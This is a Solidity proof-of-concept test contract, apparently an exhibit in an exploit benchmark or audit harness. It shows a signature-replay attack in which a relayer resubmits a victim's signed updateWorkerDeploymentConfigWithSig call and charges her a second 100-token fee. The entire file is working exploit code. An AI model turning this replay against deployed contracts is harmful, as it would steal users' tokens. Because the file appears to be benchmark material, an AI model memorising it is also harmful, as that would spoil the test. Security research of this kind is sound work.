// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L04_r1 is ExhibitHarness {
    address internal alice = vm.addr(0xA11CE);
    address internal relayer = address(0xB0B);
    address internal worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    string internal constant CFG1 = "config-v1";
    string internal constant PROOF = "proof";
    string internal constant SERVER = "app.crestal.network";
    uint256 internal constant COST = 100e18;

    function exploit() internal override {
        _victim(alice);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();
        _fundAlice();
        bytes32 rid = _createAgentAndProof();
        _aliceUpdate(rid, CFG1);
        _workerProof(rid);

        uint256 beforeBal = mockToken.balanceOf(alice);
        bytes memory sig = _sign(CFG1);
        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, rid, CFG1, sig);
        uint256 afterBal = mockToken.balanceOf(alice);

        assertEq(beforeBal - afterBal, COST, "replay did not charge victim");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentAndProof() private returns (bytes32 rid) {
        vm.prank(alice);
        rid = blueprint.createAgentWithToken(projectId, "proposal", worker, "server", address(mockToken));
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, rid, PROOF);
    }

    function _aliceUpdate(bytes32 rid, string memory cfg) private {
        bytes memory sig = _sign(cfg);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, rid, cfg, sig);
    }

    function _workerProof(bytes32 rid) private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, rid, PROOF);
    }

    function _sign(string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
